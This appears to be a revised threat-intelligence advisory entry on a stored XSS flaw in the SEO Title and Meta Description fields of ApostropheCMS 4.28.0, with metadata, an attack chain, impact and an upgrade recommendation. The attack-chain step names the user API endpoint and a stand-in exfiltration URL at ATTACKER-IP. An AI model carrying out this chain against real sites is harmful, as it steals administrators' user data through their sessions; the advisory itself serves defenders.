---
brief_id: brief-2024-01-09-apostrophe-xss
event_id: brief-2024-01-09-apostrophe-xss
revision: 3
activity_at: "2026-12-21T14:02:40Z"
revision_history:
  - revision: 2
    at: "2026-12-21T14:02:40Z"
    checksum: sha256:fe97c597e15739c56bb1a46b89acd85032bf5514bb2e15a6afe7892ab0b5bf15
    summary: 'Source chronology and scope corrected: the CVE record was published on 2026-04-15 and the cited GHSA on 2026-04-16. The inherited 2024 date is retained for immutable feed history and is not either source''s publication date. Impact wording is limited to the advisory''s authenticated-browser API/data-exposure scope. Unsupported takeover/escalation claims, mismatched or ungrounded ATT&CK attribution, unvalidated CVE-specific rules, and demonstration/reference entries misclassified as indicators were withdrawn. Browser JavaScript execution remains a supported source fact; no in-the-wild exploitation is asserted.'
    changed_fields:
      - affected_products
      - affected_vendors
      - content
      - iocs
      - lastmod
      - priority
      - priority_score
      - priority_signals
      - rules
      - ttps
      - updates
    source_urls:
      - https://github.com/CVEProject/cvelistV5/blob/main/cves/2026/35xxx/CVE-2026-35569.json
      - https://github.com/apostrophecms/apostrophe/security/advisories/GHSA-855c-r2vq-c292
  - revision: 3
    at: "2026-12-21T22:53:12Z"
    checksum: sha256:2257f25abd3ec189231016da14f25b569ff478ccafa1e7d1c6cd0e6993420b5d
    summary: Refreshed derived CVE risk data
    changed_fields:
      - cves
      - priority
      - priority_score
      - priority_signals
    maintenance: true
title: ApostropheCMS Stored XSS Vulnerability in SEO Fields Leads to Data Exposure
slug: 2024-01-09-apostrophe-xss
description: A stored cross-site scripting (XSS) vulnerability exists in SEO-related fields (SEO Title and Meta Description) in ApostropheCMS v4.28.0, allowing injection of arbitrary JavaScript into HTML contexts, performing authenticated API requests, and exfiltrating sensitive data, leading to a compromise of application confidentiality.
date: "2024-01-09T18:22:00Z"
lastmod: "2026-12-21T14:02:11Z"
type: threat
types:
  - threat
severities:
  - high
exploitation_evidence:
  status: unknown
tags:
  - apostrophecms
  - xss
  - stored-xss
  - data-exfiltration
vendors:
  - apostrophecms
products:
  - apostrophe
cves:
  - id: CVE-2026-35569
    cvss: 8.7
    epss: 0.00355
    kev_status: "false"
references:
  - https://github.com/advisories/GHSA-855c-r2vq-c292
  - https://youtu.be/FZuulua_pa8
updates:
  - at: "2026-12-21T13:37:02Z"
    level: L1
    summary: 'Source chronology and scope corrected: the CVE record was published on 2026-04-15 and the cited GHSA on 2026-04-16. The inherited 2024 date is retained for immutable feed history and is not either source''s publication date. Impact wording is limited to the advisory''s authenticated-browser API/data-exposure scope. Unsupported takeover/escalation claims, mismatched or ungrounded ATT&CK attribution, unvalidated CVE-specific rules, and demonstration/reference entries misclassified as indicators were withdrawn. Browser JavaScript execution remains a supported source fact; no in-the-wild exploitation is asserted.'
    sources:
      - editorial-review
    source_urls:
      - https://github.com/apostrophecms/apostrophe/security/advisories/GHSA-855c-r2vq-c292
      - https://github.com/CVEProject/cvelistV5/blob/main/cves/2026/35xxx/CVE-2026-35569.json
---

## Overview

A stored cross-site scripting (XSS) vulnerability has been identified in ApostropheCMS, specifically affecting version v4.28.0. The vulnerability resides within the SEO Title and Meta Description fields, where user-controlled input is not properly neutralized. An attacker can inject arbitrary JavaScript code into these fields, which is then rendered in HTML contexts such as `<title>` tags, `<meta>` attributes, and structured data (JSON-LD). This injected script executes within the browser of an authenticated user, enabling the attacker to perform actions on their behalf, including making authenticated API requests to retrieve sensitive data such as usernames, email addresses, and roles (including admin), and exfiltrating it to an attacker-controlled server. The documented impact is exposure of application data using the affected authenticated user's browser session; the advisory does not establish server takeover or a separate privilege-escalation vulnerability.

## Attack Chain

This section summarizes the advisory's authenticated-browser demonstration scenario. It does not assert in-the-wild exploitation or initial compromise; any demonstration endpoint is not an indicator of compromise.

1. An attacker logs into ApostropheCMS with an account that has permission to edit pages.
2. The attacker navigates to the page creation or editing interface within the CMS.
3. The attacker enters a malicious JavaScript payload into the SEO Title or Meta Description field. The payload is designed to execute when a user views the page.
4. The attacker saves and publishes the page with the injected XSS payload.
5. An administrator visits the published page via their web browser.
6. The XSS payload executes within the administrator's browser, using the administrator's authenticated session.
7. The JavaScript code makes an authenticated API request to `/api/v1/@apostrophecms/user` to retrieve user data.
8. The response containing sensitive user data (usernames, email addresses, roles) is then base64 encoded and exfiltrated to an attacker-controlled server at `http://ATTACKER-IP:5656/?data=BASE64_ENCODED_RESPONSE`.

## Impact

The advisory documents JavaScript execution in an authenticated administrator's browser context, session-riding API requests, and access to sensitive application data. It does not establish a separate privilege-escalation vulnerability or server takeover. ApostropheCMS versions up to and including 4.28.0 are affected; 4.29.0 is the first patched version.

## Recommendation

*   Upgrade ApostropheCMS to version 4.29.0 or later, the first patched version identified by the advisory, to remediate CVE-2026-35569.
